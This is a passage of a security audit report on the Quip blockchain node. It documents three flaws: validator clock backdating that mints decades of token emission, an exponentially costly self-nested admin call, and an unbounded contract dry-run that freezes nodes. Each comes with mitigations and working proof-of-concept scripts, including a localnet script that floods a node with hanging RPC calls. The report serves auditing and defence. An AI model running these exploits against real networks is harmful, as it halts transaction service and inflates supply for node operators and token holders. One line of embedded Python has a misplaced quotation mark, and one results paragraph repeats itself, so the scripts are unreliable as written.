BABE only requires the timestamp to match the block's own slot ([lib.rs:999](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/babe/src/lib.rs#L999)), and it takes block 1's slot as the genesis slot ([lib.rs:852](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/babe/src/lib.rs#L852)). Importing nodes defer only future slots and accept any past one ([verification.rs:88](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/consensus/babe/src/verification.rs#L88)).

So a genesis validator only has to start its node first with the system clock set to January 1970. Its node authors block 1 at an early slot with a 1970 timestamp. The honest validators import that chain, skip the missing epochs, and keep building at the real time.

The emission hook reads the previous block's timestamp, so block 2 stores the 1970 time as the anchor. The first block after a real timestamp appears then mints about 57 years of the schedule in one step:

| Block | Author and clock              | Effect                                         |
| ----- | ----------------------------- | ---------------------------------------------- |
| 1     | attacker, 1970-01-01 00:01:30 | becomes the genesis slot; era 0 starts in 1970 |
| 2     | attacker                      | emission anchor set to 90 seconds after 1970   |
| 4     | honest validator, real time   | first real timestamp                           |
| 5     | honest validator              | about 1.707 billion QUIP minted into the pots  |

Era 0 ends about a day later on the mainnet runtime and records about 570 million QUIP for validators, split by blocks authored. The attacker switches its reward destination to its stash and claims its share as spendable QUIP, about 114 million QUIP on the five-validator mainnet preset.

No code change is needed, and there is no race when the attacker starts first, because BABE has no fixed launch time. A failed attempt costs nothing, and backdated blocks are not equivocations, so nothing is slashed.

Setting `start_at` in genesis would protect only the pots, because staking still reads block 1's timestamp.

#### Impact (Critical)

One genesis validator makes a new chain mint about 1.71 billion QUIP into the reward pots at launch and makes era 0 pay about 570 million QUIP to validators, roughly 57 years of the 40 million QUIP per year schedule, including about 114 million QUIP paid to itself. The extra supply can only be removed with a runtime upgrade. Likelihood is low if the team runs all five genesis validators itself and checks block 1 before the chain goes public, but a single malicious, compromised, or misconfigured launch host is enough.

#### Mitigation

- Make a backdated first block invalid: add a launch floor to `OnTimestampSet` so any block with a timestamp before a fixed launch time is rejected. This protects the emission controller and staking era 0 together.
- Also set an explicit `start_at` in the mainnet and testnet relaunch presets, and make `accrue` refuse an anchor below the same floor.

```diff
--- a/runtime/src/configs/mod.rs
+++ b/runtime/src/configs/mod.rs
-    type OnTimestampSet = Babe;
+    type OnTimestampSet = (Babe, LaunchFloor);
+
+pub struct LaunchFloor;
+impl frame_support::traits::OnTimestampSet<u64> for LaunchFloor {
+    fn on_timestamp_set(now: u64) {
+        // 2026-11-01T00:00:00Z. An earlier timestamp makes the block invalid.
+        assert!(now >= 1_793_491_200_000, "timestamp before launch floor");
+    }
+}
```

#### Proof of Concept

The script below starts a fresh four-validator network from the in-repo `validator_rehearsal` preset, which uses the same genesis builder as the mainnet preset. Validator 4 launches first with only its process clock set to 1970 through libfaketime, using the unmodified node binary. The three honest validators then start with real clocks, import its blocks, and finalize the chain, and the script reads the result from an honest node.

Run it from a `quip-validator` checkout at `28e2436` after `cargo build --release --bin quip-network-node` and `apt install faketime`. It takes about four minutes and stops its nodes on exit.

Output of a run on 2026-11-12. The honest node imports the 1970 blocks, block 5 mints 1.707 billion QUIP, the chain is finalized, and era 0 starts in 1970:

```text
Dave authored blocks #1-#3 with 1970 timestamps
2026-11-12 15:43:38 🏆 Imported #1 (0x88cc…b44e → 0x68d7…b848)
2026-11-12 15:43:38 🏆 Imported #2 (0x68d7…b848 → 0x6699…3fc6)
2026-11-12 15:43:38 🏆 Imported #3 (0x6699…3fc6 → 0x215b…b4f7)
2026-11-12 15:43:42 👶 Epoch(s) skipped: from 1 to 124617
finalized head: #6
block | timestamp (UTC)     | StartAt (s) | ScheduledIssued (QUIP) | TotalIssuance (QUIP) | era 0 start
    1 | 1970-01-01 00:01:30 |        None |                   0.00 |         5,764,607.52 | 1970-01-01 00:01:30
    2 | 1970-01-01 00:01:54 |          90 |                   0.00 |         5,764,607.52 | 1970-01-01 00:01:30
    3 | 1970-01-01 00:02:00 |          90 |                  22.83 |         5,764,630.36 | 1970-01-01 00:01:30
    4 | 2026-11-12 15:43:42 |          90 |                  28.54 |         5,764,636.06 | 1970-01-01 00:01:30
    5 | 2026-11-12 15:43:48 |          90 |       1,707,094,874.43 |     1,712,859,481.95 | 1970-01-01 00:01:30
    6 | 2026-11-12 15:43:54 |          90 |       1,707,094,880.14 |     1,712,859,487.66 | 1970-01-01 00:01:30
```

An honest launch of the same network anchors at its real launch time and mints about 0.9 QUIP per minute, with total issuance staying at the 5.76 million QUIP genesis supply.

```bash
#!/usr/bin/env bash
# PoC: a genesis validator that launches with its host clock set to 1970 makes a
# fresh Quip chain mint ~57 years of emission, and backdates staking era 0.
# Stock quip-network-node built from quip-validator 28e2436 (no code change).
# Needs: libfaketime (apt install faketime), curl, python3. Takes ~4 minutes.
set -euo pipefail
BIN=${BIN:-$PWD/target/release/quip-network-node}
W=$(mktemp -d /tmp/quip-backdate-XXXX)
cd "$W"
trap 'pkill -f "[q]uip-network-node .*$W" || true' EXIT

# Fresh 4-validator network from the in-repo rehearsal preset. It uses the same
# genesis builder as the mainnet preset (emission enabled, start_at = None).
"$BIN" build-spec --chain validator_rehearsal --raw --disable-default-bootnode > spec.json 2>/dev/null
for v in Alice Bob Charlie Dave; do
  for s in hybrid-babe-h444 hybrid-grandpa-h244; do
    "$BIN" insert-hybrid-key --base-path "$W/${v,,}" --chain spec.json --suri "//$v" --scheme "$s" 2>/dev/null
  done
done

args() {  # name index
  echo --chain spec.json --base-path "$W/$1" --name "$1" --validator \
    --node-key "$(printf %064x "$2")" --port $((30400 + $2)) --rpc-port $((9950 + $2)) \
    --no-mdns --no-prometheus --no-telemetry --state-pruning archive
}
best() {  # index -> best block number
  curl -s -H 'Content-Type: application/json' \
    -d '{"jsonrpc":"2.0","id":1,"method":"chain_getHeader","params":[]}' "http://127.0.0.1:$((9950 + $1))" |
    python3 -c 'import sys,json; print(int(json.load(sys.stdin)["result"]["number"],16))' 2>/dev/null || echo -1
}

# 1. Dave (validator 4) launches first with his host clock at 1970-01-01T00:00:06Z.
TZ=UTC FAKETIME_DONT_FAKE_MONOTONIC=1 faketime -m -f '@1970-01-01 00:00:06' \
  "$BIN" $(args dave 4) --force-authoring > dave.log 2>&1 &
until [ "$(best 4)" -ge 3 ]; do sleep 3; done
echo "Dave authored blocks #1-#3 with 1970 timestamps"

# 2. The three honest validators start with real clocks and sync Dave's chain.
DAVE=$("$BIN" key inspect-node-key --file <(printf %064x 4))
for v in alice:1 bob:2 charlie:3; do
  "$BIN" $(args "${v%:*}" "${v#*:}") --bootnodes "/ip4/127.0.0.1/tcp/30404/p2p/$DAVE" > "${v%:*}.log" 2>&1 &
done
until [ "$(best 1)" -ge 8 ]; do sleep 3; done
grep -h -E "Imported #[1-3] |Epoch\(s\) skipped" alice.log | head -4

# 3. Read the chain from Alice's (honest) node.
python3 - <<'PY'
import json, time, urllib.request, datetime as dt
K = {
  'now':   '0xf0c365c3cf59d671eb72da0e7a4113c49f1f0515f462cdcf84e0f1d6045dfcbb',  # Timestamp::Now
  'start': '0xee00db864aad5d7be8a6e6b541234cb0d8663356b48bee46b1f511ff65e8e2f8',  # EmissionController::StartAt
  'sched': '0xee00db864aad5d7be8a6e6b541234cb03ab6a89f736efb65b0f0c141ed652f38',  # EmissionController::ScheduledIssued
  'ti':    '0xc2261276cc9d1f8598ea4b6a74b15c2f57c875e4cff74148e4628f264b974c80',  # Balances::TotalIssuance
  'era':   '0x5f3e4907f716ac89b6347d15ececedca487df464e44a534ba6b0cbb32407b587',  # Staking::ActiveEra
}
def rpc(m, p):
    r = urllib.request.Request('http://127.0.0.1:9951', json.dumps({'jsonrpc': '2.0', 'id': 1, 'method': m, 'params': p}).encode(),
                               {'Content-Type': 'application/json'})
    return json.loads(urllib.request.urlopen(r).read())['result']
le = lambda h: None if h is None else int.from_bytes(bytes.fromhex(h[2:]), 'little')
lz = lambda h: le(h) or 0  # ValueQuery items read as 0 before their first write
fin = lambda: int(rpc('chain_getHeader', [rpc('chain_getFinalizedHead', [])])['number'], 16)
while fin() < 6: time.sleep(3)
print(f"finalized head: #{fin()}")
print(f"{'block':>5} | {'timestamp (UTC)':19} | {'StartAt (s)':>11} | {'ScheduledIssued (QUIP)':>22} | {'TotalIssuance (QUIP)':>20} | era 0 start")
for n in range(1, 7):
    h = rpc('chain_getBlockHash', [n])
    g = lambda k: rpc('state_getStorage', [K[k], h])
    ts, era = le(g('now')), g('era')
    era_start = int.from_bytes(bytes.fromhex(era[12:28]), 'little') if era and era[10:12] == '01' else None
    fmt = lambda ms: dt.datetime.fromtimestamp(ms / 1000, dt.timezone.utc).strftime('%Y-%m-%d %H:%M:%S')
    print(f"{n:>5} | {fmt(ts)} | {str(le(g('start'))):>11} | {lz(g('sched')) / 1e12:>22,.2f} | {lz(g('ti')) / 1e12:>20,.2f} | {fmt(era_start) if era_start else '-'}")
PY
```

<a id="w3-003"></a>

### W3-003: A small self-nested permissionless call makes a node compute indefinitely, freezing all transaction services

| Field | Value |
|---|---|
| Severity | High |
| Scan | wp-3 (Quip pallets and runtime construction), 2026-11-09 |
| Export file | `003-a-small-self-nested-permissionless-call-makes-a-node-compute.md` |

A small self-nested permissionless call makes a node compute indefinitely, freezing all transaction services

#### Summary

One Quip admin call can carry another copy of itself inside it, and the node mis-measures the cost of such a call in a way that doubles the work for every added layer, so the cost grows as 2^N for N layers and a few dozen layers already means trillions of operations. An unauthenticated attacker can send a single request of about 120 bytes that asks the node to perform effectively unbounded CPU work, and two such requests pin the node's transaction validators so it accepts no transactions until it is restarted.

#### Description

The validator admission pallet exposes `dispatch_as_root`, the Foundation's only path to Root. Its argument is a boxed runtime call, and the runtime sets that type to the whole call enum at [validator\_onboarding.rs:80](quip-validator/runtime/src/configs/validator_onboarding.rs#L80). The inner call can therefore be another `dispatch_as_root`, nested to any depth, and each extra layer adds only two bytes to the encoding (pallet index 22, call index 3).

Every call declares a weight that the node computes up front. The weight annotation on `dispatch_as_root` is a two element tuple, and it calls `call.get_dispatch_info()` twice, once for the weight and once for the class, at [lib.rs:258](quip-validator/pallets/validator-admission/src/lib.rs#L258).

```rust
#[pallet::weight((T::WeightInfo::dispatch_as_root()
    .saturating_add(T::RootCallFilterWeight::get())
    .saturating_add(call.get_dispatch_info().call_weight),
  call.get_dispatch_info().class))]
```

The FRAME macro binds this whole tuple before it reads either element, so both calls run at [call.rs:446](polkadot-sdk/substrate/frame/support/procedural/src/pallet/expand/call.rs#L446). Computing the weight of the inner call therefore happens twice at every level.

Because each level computes the level beneath it twice, the cost doubles per level. A call nested D deep performs 2^(D+1) minus 1 weight computations. This is the whole defect: the inner dispatch info is read twice instead of being saved once.

The two calls are not merged by the optimizer. The same weight function can read storage on other call variants, for example the proof weight reads a topology map at [lib.rs:1040](quip-validator/pallets/quantum-pow/src/lib.rs#L1040). A function that can read storage is not treated as pure, so the compiler keeps both calls and the doubling survives release builds. The proof of concept confirms this empirically on an optimized build.

The weight is computed before any check. The fee query API computes it as its first action at [lib.rs:598](polkadot-sdk/substrate/frame/transaction-payment/src/lib.rs#L598). The runtime exports this API, and it is reachable over public RPC through `state_call`, which carries no safety gate and no timeout at [state\_full.rs:197](polkadot-sdk/substrate/client/rpc/src/state/state_full.rs#L197). It still runs under the safe RPC method set, because that setting only installs an extension that this method never consults.

Transaction validation reaches the same sink without any account or signature. An unsigned call passes the signature check for free at [unchecked\_extrinsic.rs:505](polkadot-sdk/substrate/primitives/runtime/src/generic/unchecked_extrinsic.rs#L505), and the executive computes its weight before the call is rejected at [lib.rs:985](polkadot-sdk/substrate/frame/executive/src/lib.rs#L985). The node does the full computation for a transaction it will ultimately refuse. The transaction submission RPC skips the same safety check, so `--rpc-methods safe` blocks neither the fee query nor the submission path.

This validation runs on a pool with only two workers, each running one job to completion with no deadline at [api.rs:147](polkadot-sdk/substrate/client/transaction-pool/src/common/api.rs#L147). Two crafted transactions occupy both workers. Every later transaction then waits, and the node accepts nothing new until restart. Dropping the connection does not cancel the work.

The transaction path needs no RPC at all. The peer transaction protocol is installed by default and hands received transactions straight to the same validation at [lib.rs:519](polkadot-sdk/substrate/client/service/src/lib.rs#L519). Any peer can submit the two crafted transactions.

The guard that was meant to stop deep nesting runs too late. A depth and call count filter exists at [slashing.rs:163](quip-validator/runtime/src/configs/slashing.rs#L163), but it is consulted only inside the dispatch body after the origin check, while the weight is computed before dispatch. The extrinsic decode depth cap of 256 sits far above the useful attack depth.

No funds move and no state changes. The harm is exhausted CPU and lost transaction service, with the attacker choosing the duration through the nesting depth.

What is specific to Quip is the double evaluation in its own pallet. Every upstream call that wraps another call binds the inner dispatch info to a variable once, so upstream wrappers cost work that grows linearly with depth. The fee API, the RPC method, the validation pool, and the peer protocol are all unmodified upstream.

#### Impact (High)

An unauthenticated attacker freezes all transaction submission on a targeted node until restart with two requests of about 120 bytes, and can repeat it after every restart. Freezing the validators stalls transaction inclusion for the whole chain, and the RPC variants additionally burn CPU at full load for an attacker chosen duration, up to effectively forever.

#### Mitigation

- Bind the inner dispatch info once in the weight annotation at [lib.rs:258](quip-validator/pallets/validator-admission/src/lib.rs#L258), as the upstream wrappers do, for example `let di = call.get_dispatch_info(); (base.saturating_add(di.call_weight), di.class)`. This makes the cost grow linearly with depth.
- As defense in depth, enforce the depth and call count bound before the weight is computed, not only inside the dispatch body.

#### Proof of Concept

The proof of concept is one runtime test that builds the self nested call, times the weight computation across depths, and extrapolates. It proves the cost quadruples for every two added levels, measured at 4.15x and 4.06x, which is the exponential signature and rules out the compiler merging the two calls on a release build.

It shows a 123 byte payload at depth 60, the real fee query API taking 494 ms at depth 26, and a depth 52 computation still running after 60 seconds, which at the measured rate of about 3.8 ns per evaluation extrapolates to centuries. It was built and run on the frozen audit runtime at spec version 120. Apply the patch and run with `cargo test --release -p quip-protocol-runtime --lib poc_run6_06_dispatch_as_root_exponential_dispatch_info -- --nocapture`.

```diff
diff --git a/runtime/src/lib.rs b/runtime/src/lib.rs
index da8128c..f0db4db 100644
--- a/runtime/src/lib.rs
+++ b/runtime/src/lib.rs
@@ -484,6 +484,125 @@ mod tests {
     use sp_core::Pair as _;
     use sp_runtime::{traits::Checkable, transaction_validity::InvalidTransaction, BuildStorage};
 
+    // ===================== PoC run6-06-H (injected) =====================
+    // dispatch_as_root's #[pallet::weight] tuple evaluates call.get_dispatch_info()
+    // TWICE per nesting level (once for .call_weight, once for .class). Because
+    // GovernanceCall = RuntimeCall the call nests itself, so computing
+    // GetDispatchInfo on a D-deep call performs 2^(D+1)-1 evaluations. This runs
+    // unauthenticated inside query_call_fee_details / transaction validation,
+    // before any origin, fee, depth, or signature check.
+    #[test]
+    fn poc_run6_06_dispatch_as_root_exponential_dispatch_info() {
+        use frame_support::dispatch::GetDispatchInfo;
+        use codec::Decode;
+        use std::collections::BTreeMap;
+        use std::hint::black_box;
+        use std::time::{Duration, Instant};
+
+        // Build D levels of ValidatorAdmission::dispatch_as_root around a trivial
+        // System::remark leaf. Each level encodes to two bytes: pallet index 22
+        // (0x16) + call index 3 (0x03).
+        fn nested(depth: u32) -> RuntimeCall {
+            let mut c: RuntimeCall = SystemCall::remark { remark: Vec::new() }.into();
+            for _ in 0..depth {
+                c = RuntimeCall::ValidatorAdmission(
+                    pallet_validator_admission::Call::<Runtime>::dispatch_as_root {
+                        call: Box::new(c),
+                    },
+                );
+            }
+            c
+        }
+
+        // (1) The attack payloads are tiny and decode cleanly. depth-60 ~= 123 bytes.
+        println!("\n[run6-06] encoded payload sizes (2*depth + 3):");
+        for d in [1u32, 30, 60] {
+            let enc = nested(d).encode();
+            let dec = RuntimeCall::decode(&mut &enc[..]).expect("round-trips through Decode");
+            assert_eq!(dec.encode(), enc);
+            println!("  depth={:>2}  encoded_len={} bytes", d, enc.len());
+        }
+
+        // (2) Time GetDispatchInfo vs depth. This is literally the first line of
+        //     query_call_fee_details (the unauthenticated state_call fee API).
+        let measure = |d: u32| -> Duration {
+            let call = nested(d);
+            let t = Instant::now();
+            let di = black_box(&call).get_dispatch_info();
+            let el = t.elapsed();
+            black_box(di);
+            el
+        };
+        println!("\n[run6-06] get_dispatch_info time vs depth (native --release):");
+        let mut times = BTreeMap::new();
+        for d in [20u32, 22, 24, 26, 28, 30] {
+            let el = measure(d);
+            times.insert(d, el);
+            println!("  depth={:>2}  get_dispatch_info = {:>13?}", d, el);
+        }
+
+        // (3) Exponential signature: ~4x per +2 levels (2x per level). If the
+        //     optimizer had merged the two calls (CSE), this would be ~1.1x and
+        //     the assert would FAIL. It does not, which empirically refutes the
+        //     "the compiler collapses the duplicate call" objection on -O.
+        let ratio = |a: u32, b: u32| times[&b].as_secs_f64() / times[&a].as_secs_f64();
+        let (r1, r2, r3) = (ratio(24, 26), ratio(26, 28), ratio(28, 30));
+        println!(
+            "\n[run6-06] ratio per +2 levels: 24->26={:.2}x  26->28={:.2}x  28->30={:.2}x   (exponential~4, linear~1.1)",
+            r1, r2, r3
+        );
+        assert!(
+            r1 > 3.0 && r2 > 3.0 && r3 > 3.0,
+            "expected ~4x per two levels (exponential, no CSE); got {:.2},{:.2},{:.2}",
+            r1, r2, r3
+        );
+
+        // (4) Per-evaluation constant and extrapolation. evals(D) = 2^(D+1)-1.
+        let evals = |d: u32| 2f64.powi(d as i32 + 1) - 1.0;
+        let ns_per = times[&30].as_secs_f64() * 1e9 / evals(30);
+        println!("\n[run6-06] measured ~{:.2} ns per evaluation; extrapolation:", ns_per);
+        for d in [40u32, 44, 60] {
+            let secs = evals(d) * ns_per / 1e9;
+            println!(
+                "  depth={:>2}  {:.2e} evals  ~= {:.2e} s  (~{:.2e} years)",
+                d, evals(d), secs, secs / 31_557_600.0
+            );
+        }
+
+        // (5) The real unauthenticated RPC sink actually triggers it. This is
+        //     exactly what state_call -> TransactionPaymentCallApi_query_call_fee_details
+        //     executes, with no account/signature/funds and under --rpc-methods safe.
+        let mut ext = sp_io::TestExternalities::new(
+            RuntimeGenesisConfig::default().build_storage().unwrap(),
+        );
+        ext.execute_with(|| {
+            let call = nested(26);
+            let t = Instant::now();
+            let _fee = TransactionPayment::query_call_fee_details(call, 0u32);
+            println!(
+                "\n[run6-06] TransactionPayment::query_call_fee_details(depth=26) = {:?}  (unauthenticated sink)",
+                t.elapsed()
+            );
+        });
+
+        // (6) "Forever" at an attacker depth: start depth 52 (2^53 ~= 9.0e15 evals,
+        //     centuries at the measured rate) and show it never returns. The
+        //     worker thread is killed when the test process exits.
+        println!("\n[run6-06] starting get_dispatch_info at depth=52 (effectively infinite)...");
+        let handle = std::thread::spawn(|| {
+            let call = nested(52);
+            black_box(call.get_dispatch_info());
+        });
+        std::thread::sleep(Duration::from_secs(60));
+        assert!(
+            !handle.is_finished(),
+            "depth-52 get_dispatch_info returned within 60s; expected effectively-forever"
+        );
+        println!("[run6-06] depth=52 STILL running after 60s -> permanent CPU burn / node wedge confirmed");
+    }
+    // =================== end PoC run6-06-H (injected) ===================
+
+
     fn signed_test_extrinsic(
         sender: &HybridPair,
         address: Address,
```

<a id="w3-004"></a>

### W3-004: Unauthenticated Contract Dry-Run Freezes a Node Until Restart

| Field | Value |
|---|---|
| Severity | High |
| Scan | wp-3 (Quip pallets and runtime construction), 2026-11-09 |
| Export file | `004-unauthenticated-contract-dry-run-freezes-a-node-until-restar.md` |

Unauthenticated Contract Dry-Run Freezes a Node Until Restart

#### Summary

A public RPC endpoint lets anyone ask the node to simulate a contract with an unlimited compute budget, so a tiny looping contract runs forever instead of being cut off. Each such request permanently occupies one of the node's limited runtime execution slots, and a few dozen requests from a single machine use them all, freezing block production, block import, and every other runtime call until the operator force restarts the process. On the current deployment, where validators serve public RPC, freezing the validators also stalls finality for the whole chain.

#### Description

| Aspect     | Normal dry-run     | Attack dry-run                             |
| ---------- | ------------------ | ------------------------------------------ |
| Gas budget | Sensible / default | "Unlimited" (Weight::MAX), no cap applied  |
| Contract   | Finishes quickly   | Loops forever                              |
| Slot       | Released in ms     | Held forever; \~64 of them freeze the node |

The contract pallet exposes two dry-run entry points that let a caller estimate the cost of a call or a deployment. Each one accepts a caller-supplied compute limit and passes it straight into the meter with no upper bound, falling back to the block limit only when the caller supplies nothing ([lib.rs:2827](polkadot-sdk/substrate/frame/revive/src/lib.rs#L2827), [lib.rs:2853](polkadot-sdk/substrate/frame/revive/src/lib.rs#L2853)).

The meter's only stop condition is a comparison of consumed weight against that limit ([weight.rs:197-203](polkadot-sdk/substrate/frame/revive/src/metering/weight.rs#L197)). When the caller passes the maximum possible weight, the comparison can never be true, because consumed weight is accumulated with saturating addition and can never exceed the maximum. The guard is therefore disabled for the whole call.

Execution itself is an interpreter loop with no independent step cap ([evm.rs:143-149](polkadot-sdk/substrate/frame/revive/src/vm/evm.rs#L143)). A four byte constructor that jumps to itself loops forever, and with the guard disabled the call never returns.

The sibling Ethereum dry-run path bounds the identical execution with a capped weight ([lib.rs:1774-1867](polkadot-sdk/substrate/frame/revive/src/lib.rs#L1774)), so the missing bound on the Substrate-mode path is an omission, not a design choice.

No authorization is required. The dry-run accepts any account whose last twelve bytes are a fixed marker, checked statelessly with no signature ([address.rs:204-213](polkadot-sdk/substrate/frame/revive/src/address.rs#L204)). The simulate-a-call variant with zero value needs no funds at all, and the simulate-a-deployment variant only needs a dust balance that is debited inside a discarded overlay and never actually spent.

The request reaches this code unauthenticated over JSON-RPC. The `state_call` method is dispatched on a blocking pool with no safety check and no timeout ([state/mod.rs:209-216](polkadot-sdk/substrate/client/rpc/src/state/mod.rs#L209)), and `--rpc-methods=safe` does not remove it. Archive nodes expose two further methods that run the same entry points.

Every runtime call runs inside one of a fixed set of 64 execution slots, acquired for the entire duration of the call with an untimed wait when none are free ([runtime.rs:101-131](polkadot-sdk/substrate/client/executor/wasmtime/src/runtime.rs#L101)). A call that never returns holds its slot forever.

Block import, block authoring, inherent checks, and transaction validation all draw from the same slots. Once the looping dry-runs hold all 64, the node's own consensus work blocks on the slot wait and never proceeds.

The node stays up and database-only queries such as `system_health` keep answering, so external health checks can still report the node as healthy while it produces and imports nothing.

A graceful stop signal does not cancel the in-flight blocking calls, so recovery needs a forced kill and restart, after which the same wave re-freezes the node.

The defective weight handling, the unguarded method, and the untimed slot wait are all unmodified upstream code. The in-scope decisions are the runtime's choice to export these entry points ([apis.rs:71](quip-validator/runtime/src/apis.rs#L71)) and the contract pallet configuration that enables contract execution for any signed origin ([configs/mod.rs:412-414](quip-validator/runtime/src/configs/mod.rs#L412)).

Section 5.3 of the audit scope asks directly whether this integration is safe for an open network, and section 6 lists an unauthenticated input that causes unbounded compute or crashes a node as something that must not happen.

#### Impact (High)

Any node that exposes public RPC can be frozen indefinitely by one machine at dust cost, losing all runtime service until a forced restart, and the attack can be repeated after each restart. Whenever validators serve public RPC, as the testnet does now and mainnet may, freezing enough of them also stalls chain finality.

#### Mitigation

- In the runtime, clamp the caller-supplied weight in both dry-run wrappers to the block limit, mirroring the bounded Ethereum path, for example `weight_limit.map(|w| w.min(blockweights.max_block)).unwrap_or(blockweights.max_block)` at [lib.rs:2827](polkadot-sdk/substrate/frame/revive/src/lib.rs#L2827) and [lib.rs:2853](polkadot-sdk/substrate/frame/revive/src/lib.rs#L2853), and apply the same bound to the PolkaVM fuel conversion.
- Keep validator RPC on loopback, serve public RPC only from separate non-validator nodes, and have the public proxy allowlist methods and cap concurrent requests.
- Report the missing clamp and the untimed executor wait upstream, since the defective lines are unmodified polkadot-sdk.

#### Proof of Concept

Apply the patch below from the repository root with `git apply poc.patch`. Run the test with `cargo test -p quip-protocol-runtime --lib poc_revive_dry_run_unbounded_weight_never_halts -- --nocapture`. Then build the node with `cargo build --release -p quip-network-node` and run `poc/localnet_freeze_attack.sh`, which drives a local `--dev` node only.

The unit test passed with the maximum-weight call still running at 20 seconds and the bounded call rejected; on the localnet the best block advanced 0, 1, 2 at baseline and then held at 4 across three six-second samples after the wave, `system_health` answered, `state_getMetadata` timed out, the log recorded 159 instance-exhaustion lines, and node memory sat at 599 MB. The best block then freezes, `system_health` still answers, `state_getMetadata` times out, and the log fills with instance-exhaustion warnings.

What is specific to this chain rather than upstream is that the entry points are exported and contract execution is enabled for any signed origin, and that the deployment serves these methods from validators. That is what turns a single node freeze into a chain-wide finality stall.

Note: The deploy dry-run must cover the new contract's existential deposit, so the script endows the dry-run origin (`0x00..00` followed by twelve `0xEE` bytes) in a local copy of the dev chain spec. That funding is a harness convenience, not part of the defect, since the simulate-a-call variant needs no funds at all.

```diff
diff --git a/poc/localnet_freeze_attack.sh b/poc/localnet_freeze_attack.sh
new file mode 100755
index 0000000..2f231f0
--- /dev/null
+++ b/poc/localnet_freeze_attack.sh
@@ -0,0 +1,74 @@
+#!/bin/bash
+# Localnet freeze PoC. Local-only; never points at any testnet/mainnet node.
+set -u
+BIN=${BIN:-target/release/quip-network-node}
+RPC="http://127.0.0.1:9944"
+# SCALE(ReviveApi_instantiate args): origin=0x..EE(32) value=0(16)
+# weight=Some(Weight::MAX, compact u64 x2)(19) sdl=None(1)
+# code=Upload([5b,60,00,56])(6) data=[](1) salt=None(1) = 76 bytes.
+P="0x0000000000000000000000000000000000000000eeeeeeeeeeeeeeeeeeeeeeee000000000000000000000000000000000113ffffffffffffffff13ffffffffffffffff0000105b6000560000"
+jq_n() { jq -r "$1" 2>/dev/null; }
+call() { curl -s --max-time "${2:-8}" -H 'Content-Type: application/json' -d "$1" "$RPC"; }
+bn() { call '{"jsonrpc":"2.0","id":1,"method":"chain_getHeader","params":[]}' 5 | jq_n '.result.number'; }
+
+echo "=== dev chain spec: endow the dry-run origin 0x00..00 ++ 0xEE x 12 ==="
+SPEC=$(mktemp -d)
+$BIN build-spec --chain dev > $SPEC/dev.json 2>/dev/null
+python3 - $SPEC/dev.json <<PY
+import hashlib, json, sys
+ALPH = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
+payload = bytes([42]) + bytes(20) + b"\xee" * 12
+data = payload + hashlib.blake2b(b"SS58PRE" + payload, digest_size="64).digest()[:2]"
+n, ss58 = int.from_bytes(data, "big"), ""
+while n:
+    n, r = divmod(n, 58)
+    ss58 = ALPH[r] + ss58
+spec = json.load(open(sys.argv[1]))
+spec["genesis"]["runtimeGenesis"]["patch"]["balances"]["balances"].append([ss58, 1000 * 10**12])
+json.dump(spec, open(sys.argv[1], "w"))
+PY
+$BIN build-spec --chain $SPEC/dev.json --raw> $SPEC/raw.json 2>/dev/null
+
+echo "=== starting node (dev, Aglais RPC flags) ==="
+$BIN --dev --chain $SPEC/raw.json --tmp --force-authoring --rpc-port 9944 --unsafe-rpc-external --rpc-methods=safe --rpc-cors=all --name pocnode >/tmp/node.log 2>&1 &
+NODE_PID=$!
+echo "node pid=$NODE_PID"
+
+for i in $(seq 1 60); do
+  h=$(bn); [ -n "$h" ] && [ "$h" != "null" ] && { echo "rpc ready, head=$h"; break; }
+  sleep 2
+done
+
+echo "=== BASELINE: best block should advance ==="
+for i in 1 2 3; do echo "  best=$(bn) t=$(date +%T)"; sleep 6; done
+
+echo "=== ENCODING CHECK: one dry-run call must HANG (124=timeout=correct payload) ==="
+call "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"state_call\",\"params\":[\"ReviveApi_instantiate\",\"$P\"]}" 8 >/tmp/single.out
+echo "  single-call exit=$? ; body=$(cat /tmp/single.out | head -c 160)"
+
+echo "=== FIRING 75 concurrent dry-run calls (each hangs, holds one wasm slot) ==="
+for i in $(seq 1 75); do
+  curl -s -H 'Content-Type: application/json' \
+    -d "{\"jsonrpc\":\"2.0\",\"id\":$i,\"method\":\"state_call\",\"params\":[\"ReviveApi_instantiate\",\"$P\"]}" "$RPC" >/dev/null 2>&1 &
+done
+echo "  launched $(jobs -p | wc -l) calls; waiting 24s for slot saturation"
+sleep 24
+
+echo "=== POST-ATTACK: best block should be FROZEN ==="
+for i in 1 2 3; do echo "  best=$(bn) t=$(date +%T)"; sleep 6; done
+
+echo "=== system_health (DB-only, should ANSWER) ==="
+call '{"jsonrpc":"2.0","id":1,"method":"system_health","params":[]}' 8; echo " (exit=$?)"
+
+echo "=== state_getMetadata (runtime, should HANG -> 124) ==="
+call '{"jsonrpc":"2.0","id":1,"method":"state_getMetadata","params":[]}' 8 >/dev/null; echo "  metadata exit=$?"
+
+echo "=== node log: WASM instance exhaustion ==="
+echo "  count=$(grep -c 'Ran out of free WASM instances' /tmp/node.log)"
+grep 'Ran out of free WASM instances' /tmp/node.log | tail -2
+echo "=== node RSS (MB) ==="
+ps -o rss= -p $NODE_PID 2>/dev/null | awk '{printf "  %d MB\n",$1/1024}'
+
+echo "=== cleanup ==="
+PIDS="$NODE_PID $(jobs -p)"; disown -a; kill -9 $PIDS 2>/dev/null
+echo "DONE"
diff --git a/runtime/src/lib.rs b/runtime/src/lib.rs
index 51d6e8d..924929a 100644
--- a/runtime/src/lib.rs
+++ b/runtime/src/lib.rs
@@ -1645,6 +1645,68 @@ mod tests {
             );
         });
     }
+
+    // PoC: the Substrate-mode ReviveApi dry-run honors a caller-supplied weight
+    // limit with no upper clamp. Weight::MAX removes the meter's only stop
+    // condition, so a looping EVM constructor never returns OutOfGas and the
+    // call never terminates. A small limit rejects the same contract, which
+    // isolates the missing clamp as the defect. The runtime exports this via
+    // ReviveApi (apis.rs) and it is reachable unauthenticated through state_call.
+    #[test]
+    fn poc_revive_dry_run_unbounded_weight_never_halts() {
+        use core::time::Duration;
+        use frame_support::{traits::Currency, weights::Weight};
+        use pallet_revive::{Code, ExecConfig, TransactionLimits};
+        use sp_core::{crypto::AccountId32, U256};
+
